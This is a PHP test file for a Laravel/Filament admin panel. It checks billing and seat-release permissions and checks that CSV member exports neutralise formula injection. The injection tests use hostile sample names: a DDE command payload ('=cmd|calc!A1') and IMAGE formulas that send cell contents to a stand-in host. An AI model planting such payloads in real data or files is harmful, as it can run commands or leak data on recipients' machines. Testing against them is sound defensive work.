<?php

use App\Enums\OrganizationRole;
use App\Filament\Resources\Organizations\Pages\ViewOrganization;
use App\Filament\Resources\Organizations\RelationManagers\MembersRelationManager;
use App\Models\OrganizationInvoice;
use App\Models\OrganizationMember;
use App\Models\User;
use App\Services\Organizations\OrganizationService;
use App\Services\Organizations\OrganizationUsageService;
use App\Services\Organizations\SeatService;
use Database\Seeders\PlansSeeder;
use Database\Seeders\RolesAndPermissionsSeeder;
use Filament\Actions\Testing\TestAction;
use Filament\Facades\Filament;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Livewire\Livewire;
use Tests\Feature\Organizations\OrganizationTestSupport;

uses(RefreshDatabase::class);

beforeEach(function (): void {
    $this->seed(RolesAndPermissionsSeeder::class);
    app(PlansSeeder::class)->run();
    config()->set('organizations.enabled', true);
});

// Reading a school is `payments.view`; moving its paid seats is not.
it('refuses a seat release from the admin members table to read-only billing staff', function (): void {
    $organization = OrganizationTestSupport::organization();
    $licence = OrganizationTestSupport::licence($organization, 3);
    $member = OrganizationTestSupport::member($organization);

    app(SeatService::class)->activate($member);

    $viewer = User::factory()->create();
    $viewer->givePermissionTo(config('admin.permissions.payments_view'));

    $this->actingAs($viewer->fresh(), 'admin');
    Filament::setCurrentPanel('admin');

    Livewire::test(MembersRelationManager::class, [
        'ownerRecord' => $organization->refresh(),
        'pageClass' => ViewOrganization::class,
    ])->assertActionDisabled(TestAction::make('releaseSeat')->table($member->refresh()));

    expect($member->refresh()->consumesSeat())->toBeTrue()
        ->and($licence->refresh()->seats_used)->toBe(1);
});

it('keeps the organization invoice list on the billing permissions', function (): void {
    $operator = User::factory()->create();
    $operator->givePermissionTo(config('admin.permissions.admin_access'));

    $viewer = User::factory()->create();
    $viewer->givePermissionTo(config('admin.permissions.payments_view'));

    expect($operator->fresh()->can('viewAny', OrganizationInvoice::class))->toBeFalse()
        ->and($viewer->fresh()->can('viewAny', OrganizationInvoice::class))->toBeTrue();
});

// A member name is user input and the export is opened in a spreadsheet.
it('neutralizes a formula in an exported member name', function (): void {
    $organization = OrganizationTestSupport::organization();
    OrganizationTestSupport::licence($organization, 3);

    $teacher = User::factory()->create(['name' => '=cmd|calc!A1']);
    app(SeatService::class)->activate(OrganizationTestSupport::member($organization, $teacher));

    $csv = app(OrganizationUsageService::class)->csv($organization, 'en');

    expect($csv)->toContain("'=cmd|calc!A1")
        ->and($csv)->not->toContain(',=cmd|calc!A1')
        ->and($csv)->not->toContain("\n=cmd|calc!A1");
});

it('keeps every exported member name inside one text cell for comma and semicolon readers', function (string $name): void {
    $organization = OrganizationTestSupport::organization();
    OrganizationTestSupport::licence($organization, 3);
    app(SeatService::class)->activate(OrganizationTestSupport::member($organization, User::factory()->create(['name' => $name])));

    $lines = array_values(array_filter(explode("\n", substr(app(OrganizationUsageService::class)->csv($organization, 'en'), 3))));
    $columns = count(str_getcsv($lines[0], ',', '"', ''));

    expect($columns)->toBeGreaterThan(4);

    foreach ($lines as $line) {
        expect(str_getcsv($line, ',', '"', ''))->toHaveCount($columns);

        foreach ([',', ';'] as $separator) {
            foreach (str_getcsv($line, $separator, '"', '') as $cell) {
                expect((string) $cell)->not->toMatch('/^\s*[=+\-@]/');
            }
        }
    }
})->with([
    'semicolons in the name' => ['A;=IMAGE(C3&A2);https://example.test/?x=;'],
    'a backslash before a quote' => ['A\\",=IMAGE(C3&B2),https://example.test/?x=,\\"'],
    'spaces after a separator' => ['A\\",  +1,\\"'],
]);

it('exports an ordinary member name unchanged', function (string $name): void {
    $organization = OrganizationTestSupport::organization();
    OrganizationTestSupport::licence($organization, 3);
    app(SeatService::class)->activate(OrganizationTestSupport::member($organization, User::factory()->create(['name' => $name])));

    $names = array_map(
        static fn (string $line): string => (string) str_getcsv($line, ',', '"', '')[0],
        explode("\n", app(OrganizationUsageService::class)->csv($organization, 'en')),
    );

    expect($names)->toContain($name);
})->with(["O'g'il", 'Ali-Vali', 'A-1 =B', 'Karimov, Ali']);

/**
 * QA-03: an ownership transfer leaves the previous owner `admin` with no seat. The row
 * action gated on `consumesSeat()` was hidden for exactly that state, so the panel had no
 * way to take back a management role that `manage` still answers yes for. The API sibling
 * is covered; this is the same gate on the Filament surface.
 */
it('offers the seat release for the seatless admin an ownership transfer left behind', function (): void {
    $owner = User::factory()->create();
    $organization = OrganizationTestSupport::organization($owner);
    OrganizationTestSupport::licence($organization, 3);

    $successor = User::factory()->create();
    $organization->forceFill(['owner_user_id' => $successor->getKey()])->save();
    app(OrganizationService::class)->syncOwnerMembership($organization, (int) $owner->getKey());

    $previous = OrganizationMember::query()
        ->where('organization_id', $organization->getKey())
        ->where('user_id', $owner->getKey())
        ->firstOrFail();

    expect($previous->role)->toBe(OrganizationRole::Admin)
        ->and($previous->consumesSeat())->toBeFalse();

    $manager = User::factory()->create();
    $manager->givePermissionTo(config('admin.permissions.payments_manage'));

    $this->actingAs($manager->fresh(), 'admin');
    Filament::setCurrentPanel('admin');

    Livewire::test(MembersRelationManager::class, [
        'ownerRecord' => $organization->refresh(),
        'pageClass' => ViewOrganization::class,
    ])
        ->assertActionVisible(TestAction::make('releaseSeat')->table($previous))
        ->callAction(TestAction::make('releaseSeat')->table($previous));

    expect($previous->refresh()->role)->toBe(OrganizationRole::Teacher);
});
